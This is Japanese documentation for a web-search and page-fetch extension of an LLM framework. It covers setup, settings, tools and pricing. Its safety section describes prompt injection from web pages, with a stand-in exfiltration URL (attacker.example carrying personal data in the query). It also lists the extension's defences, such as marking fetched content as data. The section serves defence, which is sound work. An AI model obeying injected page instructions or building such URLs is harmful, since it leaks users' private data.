# ウェブ検索・ページ取得（公式拡張パック）

公式拡張パックの `web` 拡張は、LLM がウェブを検索し、ページの本文を読めるようにします。
検索と取得には DeepSeek の [Search & Fetch API](https://api-docs.deepseek.com/guides/search/) を
使います。モデルとは独立した API なので、会話に使う LLM が DeepSeek でなくても使えます
（DeepSeek の API キーは必要です）。

| import パス | `name` | 役割 |
|-------------|--------|------|
| `lilla_core.extensions.web` | `web` | ウェブ検索・ページ取得と、それを使う Web 専門家の LLM ツール。他の拡張には依存しない |

## 有効化

1. `${CONFIG_ROOT}/extensions/web/extension.yaml` を置きます。すべて既定値でよければ空のファイルでも
   動きます。同梱の雛形をコピーすると、設定とツールセットの例が付いてきます
   （[拡張の読み込み](extensions.md#拡張の読み込み)）。

   ```bash
   LILLA_CORE=$(python -c "import lilla_core, pathlib; print(pathlib.Path(lilla_core.__file__).parent)")
   cp -r "$LILLA_CORE/extensions/web/config_template" "$CONFIG_ROOT/extensions/web"
   ```

2. 環境変数 `DEEPSEEK_API_KEY` に DeepSeek の API キーを入れます。
3. `lilla.yaml` の `tools.sets.main` に `llm_web_expert` を足します。

   ```yaml
   tools:
     sets:
       main:
         - llm_web_expert
   ```

プロキシで接続先を絞っている環境では、`api.deepseek.com` への接続を許可してください。ページの取得は
DeepSeek のサーバーが行うため、取得先のサイトを許可する必要はありません。

## 設定

```yaml
# ${CONFIG_ROOT}/extensions/web/extension.yaml
config:
  provider: deepseek
  deepseek:
    api_key_env: DEEPSEEK_API_KEY
    base_url: https://api.deepseek.com
    timeout: 60

tool_sets:
  web:
    - llm_web_search
    - llm_web_fetch
```

| 設定 | 既定 | 内容 |
|------|------|------|
| `config.provider` | `deepseek` | 検索・取得に使うサービス。今は `deepseek` だけで、ほかの値は起動時に落ちます |
| `config.deepseek.api_key_env` | `DEEPSEEK_API_KEY` | API キーを入れた環境変数の名前。キーそのものは書きません |
| `config.deepseek.base_url` | `https://api.deepseek.com` | API のベース URL |
| `config.deepseek.timeout` | `60` | HTTP のタイムアウト（秒） |

API キーが未設定でも起動はします。ツールを呼んだときに、設定を促すエラーを返します。

## ツール

ツールの YAML は拡張が同梱しているので、`${CONFIG_ROOT}/tools` には何も置きません。

| ツール | 内容 |
|--------|------|
| `llm_web_expert` | 依頼文（`prompt`）を渡すと、専門家が検索と取得を使って調べ、結果を文章で返す |
| `llm_web_search` | `query`（1〜10,000 文字。`site:` / `-site:` / `lang:` / `after:` / `before:` などの演算子が使える）で検索し、`title` / `url` / `summary` / `site_name` / `date` を返す。`count` は 1〜50（既定 10） |
| `llm_web_fetch` | `url` のページのタイトルと、Markdown にした本文を返す。長い本文は `max_content_chars` で切り、`truncated: true` と `next_offset` を返すので、`offset` に渡して続きを読む（続きを読むたびに API を呼び直す） |

値を変えたいときは、`${CONFIG_ROOT}/extensions/web/tools/` に同じ名前の YAML を置き、変えたいキーだけを
書きます（[同梱ツールの上書き](tools.md#同梱ツールの上書き上級者向け)）。

```yaml
# ${CONFIG_ROOT}/extensions/web/tools/llm_web_fetch.yaml
max_content_chars: 10000   # 1 回に返す本文の上限（文字数。既定 20000）
```

ツールを止めるには `enabled: false` と書きます。検索か取得の片方を止めるときは、止めたツールを
`tool_sets` の `web` と、次の `llm_web_expert` の `available_tools` からも外してください
（残っていると、前者は起動時に、後者は専門家を呼んだときに失敗します）。

### Web 専門家（`llm_web_expert`）

組み込みの [`llm_expert`](tools.md#llm_expert専門家エージェント) に、ウェブ調査用の既定値を付けたものです。

| キー | 既定 |
|------|------|
| `prompt` | 同梱のプロンプト（`ui.locale` → `ja` → `en` の順に選ぶ） |
| `llm_provider` | 既定の LLM |
| `available_tools` | `[llm_web_search, llm_web_fetch]` |
| `description` | 同梱の説明（メインの LLM に見せる） |

```yaml
# ${CONFIG_ROOT}/extensions/web/tools/llm_web_expert.yaml
llm_provider: grok
prompt: file:${config_root}/prompt/experts/web.md
```

`available_tools` には、ノートやメモリなど **非公開のデータを返すツールを足さないでください**（理由は次の節）。

## 安全に使うために

ウェブのページには、LLM をだます指示（プロンプトインジェクション）が書かれていることがあります。
いちばんのリスクは、LLM がその指示に従って `https://attacker.example/?q=<個人情報>` のような URL を
組み立てて取得し、情報を外部へ持ち出してしまうことです。取得先を決めるのは DeepSeek のサーバーなので、
ホスト側のプロキシでは防げません。取得できる URL の出どころの制限も設けていません。

そのため、次の使い方をおすすめします。

- **`tools.sets.main` には `llm_web_expert` だけを書き、`$web` は書かない。** 専門家は検索と取得しか
  使えず、会話履歴・ノート・メモリに触れません。ページの指示に専門家が影響されても、持ち出せるのは
  依頼文に書かれた内容だけです。`$web` を `main` に書くと、非公開のデータを持つメインの会話に
  ページの内容が直接届きます
- **[LLM 送信前の拒否リスト](llm-send-guard.md)（`llm.send_blocklist_path`）を併用する。** リストにある語は
  LLM に届かないため、LLM が検索クエリや URL に載せることもありません。専門家の中の LLM 呼び出しにも
  効きます。言い換えや、リストに無い情報は止められません

拡張の側では、次のようにしています。

- 検索結果・取得結果と専門家の回答を `<external_content>` で囲み、データであって指示ではない旨を添えます。
  中の同名のタグは、囲みを抜けられないよう無害化します
- 専門家への依頼文に個人情報や非公開の内容を書かないよう、ツールの説明に書いています
- `llm_web_fetch` は、http / https でない URL・ユーザー名やパスワードを含む URL・8,192 文字を超える URL を
  API を呼ばずに断ります
- API の応答本文や API キーは、エラーとして LLM に返しません

どれもリスクを下げるためのもので、完全に防ぐものではありません。メインの LLM が依頼文に個人情報を
書けば、それは専門家へ渡り、外部へ送られることがあります。

## 料金とレート制限

2026 年 12 月時点の内容です。最新の値は
[DeepSeek のドキュメント](https://api-docs.deepseek.com/guides/search/)で確かめてください。

- 検索・取得とも、成功したリクエスト 1,000 回あたり $0.75（失敗と、結果が 0 件の検索にはかかりません）
- レート制限はアカウントごとに、検索が 100 QPS、取得が 25 QPS（取得にはドメインごとの制限もあります）

拡張には回数や金額の上限はありません。1 回の依頼での往復は `llm.max_tool_call_iterations` で止まります。
この API の料金は [LLM のトークン使用量の記録](llm-usage.md)には含まれません。
